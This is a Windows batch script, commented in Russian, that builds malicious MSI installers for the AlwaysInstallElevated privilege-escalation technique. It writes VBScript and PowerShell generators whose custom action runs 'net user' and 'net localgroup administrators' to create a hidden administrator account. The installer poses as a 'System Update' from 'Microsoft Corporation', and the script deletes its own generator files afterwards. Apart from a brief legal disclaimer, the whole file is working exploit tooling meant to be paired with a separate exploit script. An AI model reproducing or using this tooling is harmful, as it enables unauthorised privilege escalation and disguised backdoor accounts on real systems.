@echo off
setlocal enabledelayedexpansion

:: ========================================================================
:: LEGAL NOTICE / ПРАВОВОЕ УВЕДОМЛЕНИЕ
:: ========================================================================
:: This software is for EDUCATIONAL and AUTHORIZED TESTING ONLY!
:: Read LICENSE.md before use. User is responsible for legal compliance.
:: 
:: Данное ПО только для ОБРАЗОВАТЕЛЬНЫХ и АВТОРИЗОВАННЫХ ТЕСТОВ!
:: Прочтите LICENSE.md перед использованием. Пользователь несет ответственность.
:: ========================================================================

:: Цвета для вывода
set "RED=[91m"
set "GREEN=[92m"
set "YELLOW=[93m"
set "BLUE=[94m"
set "NC=[0m"

echo %BLUE%=== MSI Generator через VBScript ===%NC%
echo.

:: Параметры по умолчанию
set "DEFAULT_USERNAME=hackuser"
set "DEFAULT_PASSWORD=P@ssw0rd123!"

:: Получаем параметры от пользователя
set /p "USERNAME=Имя пользователя (по умолчанию %DEFAULT_USERNAME%): "
if "%USERNAME%"=="" set "USERNAME=%DEFAULT_USERNAME%"

set /p "PASSWORD=Пароль (по умолчанию %DEFAULT_PASSWORD%): "
if "%PASSWORD%"=="" set "PASSWORD=%DEFAULT_PASSWORD%"

echo.
echo %BLUE%[*] Параметры:%NC%
echo %YELLOW%    Пользователь: %USERNAME%%NC%
echo %YELLOW%    Пароль: %PASSWORD%%NC%
echo.

:: Создаем VBScript для генерации MSI
echo %YELLOW%[*] Создание VBScript генератора MSI...%NC%

:: Основной VBScript для создания MSI
cat > create_msi.vbs << 'EOF'
Option Explicit

Dim installer, database, view, record
Dim msiPath, username, password, command

' Получаем параметры из аргументов командной строки
If WScript.Arguments.Count < 3 Then
    WScript.Echo "Использование: cscript create_msi.vbs <путь_к_msi> <имя_пользователя> <пароль>"
    WScript.Quit 1
End If

msiPath = WScript.Arguments(0)
username = WScript.Arguments(1)
password = WScript.Arguments(2)

' Команда для создания пользователя и добавления в администраторы
command = "cmd.exe /c net user " & username & " " & password & " /add && net localgroup administrators " & username & " /add"

' Создаем объект Windows Installer
Set installer = CreateObject("WindowsInstaller.Installer")

' Создаем новую базу данных MSI
Set database = installer.OpenDatabase(msiPath, 1)

' Создаем таблицу Property
database.OpenView("CREATE TABLE `Property` (`Property` CHAR(72) NOT NULL, `Value` LONGCHAR NOT NULL PRIMARY KEY `Property`)").Execute

' Добавляем основные свойства
Set view = database.OpenView("INSERT INTO `Property` (`Property`, `Value`) VALUES (?, ?)")
Set record = installer.CreateRecord(2)

' Основные свойства MSI
record.StringData(1) = "ProductCode"
record.StringData(2) = "{" & CreateGUID() & "}"
view.Execute record

record.StringData(1) = "ProductName"
record.StringData(2) = "System Update"
view.Execute record

record.StringData(1) = "ProductVersion"
record.StringData(2) = "1.0.0"
view.Execute record

record.StringData(1) = "Manufacturer"
record.StringData(2) = "Microsoft Corporation"
view.Execute record

record.StringData(1) = "UpgradeCode"
record.StringData(2) = "{" & CreateGUID() & "}"
view.Execute record

' Создаем таблицу CustomAction
database.OpenView("CREATE TABLE `CustomAction` (`Action` CHAR(72) NOT NULL, `Type` SHORT NOT NULL, `Source` CHAR(72), `Target` LONGCHAR, `ExtendedType` LONG PRIMARY KEY `Action`)").Execute

' Добавляем пользовательское действие
Set view = database.OpenView("INSERT INTO `CustomAction` (`Action`, `Type`, `Source`, `Target`) VALUES (?, ?, ?, ?)")
Set record = installer.CreateRecord(4)

record.StringData(1) = "RunCommand"
record.IntegerData(2) = 50  ' Тип: запуск EXE файла
record.StringData(3) = "cmd.exe"
record.StringData(4) = "/c " & command
view.Execute record

' Создаем таблицу InstallExecuteSequence
database.OpenView("CREATE TABLE `InstallExecuteSequence` (`Action` CHAR(72) NOT NULL, `Condition` CHAR(255), `Sequence` SHORT PRIMARY KEY `Action`)").Execute

' Добавляем действие в последовательность установки
Set view = database.OpenView("INSERT INTO `InstallExecuteSequence` (`Action`, `Condition`, `Sequence`) VALUES (?, ?, ?)")
Set record = installer.CreateRecord(3)

record.StringData(1) = "RunCommand"
record.StringData(2) = ""
record.IntegerData(3) = 6600
view.Execute record

' Создаем таблицу Feature
database.OpenView("CREATE TABLE `Feature` (`Feature` CHAR(38) NOT NULL, `Feature_Parent` CHAR(38), `Title` LONGCHAR, `Description` LONGCHAR, `Display` SHORT, `Level` SHORT NOT NULL, `Directory_` CHAR(72), `Attributes` SHORT NOT NULL PRIMARY KEY `Feature`)").Execute

Set view = database.OpenView("INSERT INTO `Feature` (`Feature`, `Feature_Parent`, `Title`, `Description`, `Display`, `Level`, `Directory_`, `Attributes`) VALUES (?, ?, ?, ?, ?, ?, ?, ?)")
Set record = installer.CreateRecord(8)

record.StringData(1) = "DefaultFeature"
record.StringData(2) = ""
record.StringData(3) = "Default Feature"
record.StringData(4) = "Default Feature"
record.IntegerData(5) = 1
record.IntegerData(6) = 1
record.StringData(7) = "TARGETDIR"
record.IntegerData(8) = 0
view.Execute record

' Создаем таблицу Directory
database.OpenView("CREATE TABLE `Directory` (`Directory` CHAR(72) NOT NULL, `Directory_Parent` CHAR(72), `DefaultDir` LONGCHAR NOT NULL PRIMARY KEY `Directory`)").Execute

Set view = database.OpenView("INSERT INTO `Directory` (`Directory`, `Directory_Parent`, `DefaultDir`) VALUES (?, ?, ?)")
Set record = installer.CreateRecord(3)

record.StringData(1) = "TARGETDIR"
record.StringData(2) = ""
record.StringData(3) = "SourceDir"
view.Execute record

' Сохраняем изменения
database.Commit

WScript.Echo "MSI файл успешно создан: " & msiPath

' Функция для генерации GUID
Function CreateGUID()
    Dim guid
    Set guid = CreateObject("Scriptlet.TypeLib")
    CreateGUID = Mid(guid.Guid, 2, 36)
End Function
EOF

:: Создаем конкретные MSI файлы
echo %YELLOW%[*] Создание MSI файла через VBScript...%NC%

cscript //nologo create_msi.vbs "adduser_vbscript.msi" "%USERNAME%" "%PASSWORD%" 2>nul
if exist "adduser_vbscript.msi" (
    echo %GREEN%[+] Создан: adduser_vbscript.msi%NC%
) else (
    echo %RED%[-] Ошибка создания MSI через VBScript%NC%
    echo %YELLOW%[*] Попробуем альтернативный метод...%NC%
    goto :alternative_method
)

goto :create_additional_files

:alternative_method
echo %YELLOW%[*] Создание MSI через альтернативный VBScript метод...%NC%

:: Создаем упрощенный VBScript
echo Dim installer, database > simple_msi.vbs
echo Set installer = CreateObject("WindowsInstaller.Installer") >> simple_msi.vbs
echo Set database = installer.OpenDatabase("adduser_simple_vbs.msi", 1) >> simple_msi.vbs
echo database.OpenView("CREATE TABLE `CustomAction` (`Action` CHAR(72) NOT NULL, `Type` SHORT NOT NULL, `Source` CHAR(72), `Target` LONGCHAR PRIMARY KEY `Action`)").Execute >> simple_msi.vbs
echo database.OpenView("INSERT INTO `CustomAction` (`Action`, `Type`, `Source`, `Target`) VALUES ('RunCmd', 50, 'cmd.exe', '/c net user %USERNAME% %PASSWORD% /add ^&^& net localgroup administrators %USERNAME% /add')").Execute >> simple_msi.vbs
echo database.OpenView("CREATE TABLE `InstallExecuteSequence` (`Action` CHAR(72) NOT NULL, `Condition` CHAR(255), `Sequence` SHORT PRIMARY KEY `Action`)").Execute >> simple_msi.vbs
echo database.OpenView("INSERT INTO `InstallExecuteSequence` (`Action`, `Condition`, `Sequence`) VALUES ('RunCmd', '', 6600)").Execute >> simple_msi.vbs
echo database.Commit >> simple_msi.vbs
echo WScript.Echo "Simple MSI created successfully" >> simple_msi.vbs

cscript //nologo simple_msi.vbs 2>nul
if exist "adduser_simple_vbs.msi" (
    echo %GREEN%[+] Создан: adduser_simple_vbs.msi%NC%
) else (
    echo %RED%[-] Не удалось создать MSI через VBScript%NC%
)

:create_additional_files
:: Создаем PowerShell версию MSI генератора
echo %YELLOW%[*] Создание PowerShell версии MSI генератора...%NC%

echo # PowerShell MSI Generator > create_msi.ps1
echo param^( >> create_msi.ps1
echo     [string]$Username = "%USERNAME%", >> create_msi.ps1
echo     [string]$Password = "%PASSWORD%", >> create_msi.ps1
echo     [string]$OutputFile = "adduser_powershell.msi" >> create_msi.ps1
echo ^) >> create_msi.ps1
echo. >> create_msi.ps1
echo $Command = "cmd.exe /c net user $Username $Password /add `&`& net localgroup administrators $Username /add" >> create_msi.ps1
echo. >> create_msi.ps1
echo try { >> create_msi.ps1
echo     $Installer = New-Object -ComObject WindowsInstaller.Installer >> create_msi.ps1
echo     $Database = $Installer.OpenDatabase($OutputFile, 1) >> create_msi.ps1
echo. >> create_msi.ps1
echo     # Создаем таблицу CustomAction >> create_msi.ps1
echo     $Database.OpenView("CREATE TABLE ``CustomAction`` (``Action`` CHAR(72) NOT NULL, ``Type`` SHORT NOT NULL, ``Source`` CHAR(72), ``Target`` LONGCHAR PRIMARY KEY ``Action``)").Execute() >> create_msi.ps1
echo. >> create_msi.ps1
echo     # Добавляем команду >> create_msi.ps1
echo     $Database.OpenView("INSERT INTO ``CustomAction`` (``Action``, ``Type``, ``Source``, ``Target``) VALUES ('RunCmd', 50, 'cmd.exe', '/c $Command')").Execute() >> create_msi.ps1
echo. >> create_msi.ps1
echo     # Создаем последовательность выполнения >> create_msi.ps1
echo     $Database.OpenView("CREATE TABLE ``InstallExecuteSequence`` (``Action`` CHAR(72) NOT NULL, ``Condition`` CHAR(255), ``Sequence`` SHORT PRIMARY KEY ``Action``)").Execute() >> create_msi.ps1
echo     $Database.OpenView("INSERT INTO ``InstallExecuteSequence`` (``Action``, ``Condition``, ``Sequence``) VALUES ('RunCmd', '', 6600)").Execute() >> create_msi.ps1
echo. >> create_msi.ps1
echo     $Database.Commit() >> create_msi.ps1
echo     Write-Host "PowerShell MSI created successfully: $OutputFile" -ForegroundColor Green >> create_msi.ps1
echo } catch { >> create_msi.ps1
echo     Write-Host "Error creating MSI: $_" -ForegroundColor Red >> create_msi.ps1
echo } >> create_msi.ps1

:: Запускаем PowerShell генератор
powershell -ExecutionPolicy Bypass -File create_msi.ps1 2>nul
if exist "adduser_powershell.msi" (
    echo %GREEN%[+] Создан: adduser_powershell.msi%NC%
) else (
    echo %RED%[-] Не удалось создать MSI через PowerShell%NC%
)

:: Создаем информационный файл
echo %YELLOW%[*] Создание информационного файла...%NC%
echo === MSI Files Information (VBScript) === > msi_vbscript_info.txt
echo Создано: %date% %time% >> msi_vbscript_info.txt
echo Пользователь: %USERNAME% >> msi_vbscript_info.txt
echo Пароль: %PASSWORD% >> msi_vbscript_info.txt
echo. >> msi_vbscript_info.txt
echo Созданные файлы: >> msi_vbscript_info.txt
if exist "adduser_vbscript.msi" echo - adduser_vbscript.msi (основной VBScript) >> msi_vbscript_info.txt
if exist "adduser_simple_vbs.msi" echo - adduser_simple_vbs.msi (упрощенный VBScript) >> msi_vbscript_info.txt
if exist "adduser_powershell.msi" echo - adduser_powershell.msi (PowerShell генератор) >> msi_vbscript_info.txt
echo. >> msi_vbscript_info.txt
echo Использование: >> msi_vbscript_info.txt
echo - Поместите MSI файлы в ту же директорию что и основной эксплойт >> msi_vbscript_info.txt
echo - Запустите expl_AlwaysInstallElevated.bat >> msi_vbscript_info.txt
echo - MSI файлы будут использованы автоматически >> msi_vbscript_info.txt

echo %GREEN%[+] Создан: msi_vbscript_info.txt%NC%

:: Показываем результаты
echo.
echo %BLUE%[*] Созданные MSI файлы:%NC%
for %%f in (*.msi) do (
    if exist "%%f" (
        echo %GREEN%[+] %%f%NC%
        for %%s in ("%%f") do echo %YELLOW%    Размер: %%~zs байт%NC%
    )
)

:: Очистка временных файлов
echo.
echo %BLUE%[*] Очистка временных файлов...%NC%
del /f /q create_msi.vbs simple_msi.vbs create_msi.ps1 2>nul

echo.
echo %GREEN%[+] MSI файлы созданы через VBScript/PowerShell!%NC%
echo %YELLOW%[*] Используйте их с основным эксплойт скриптом%NC%
echo.
pause
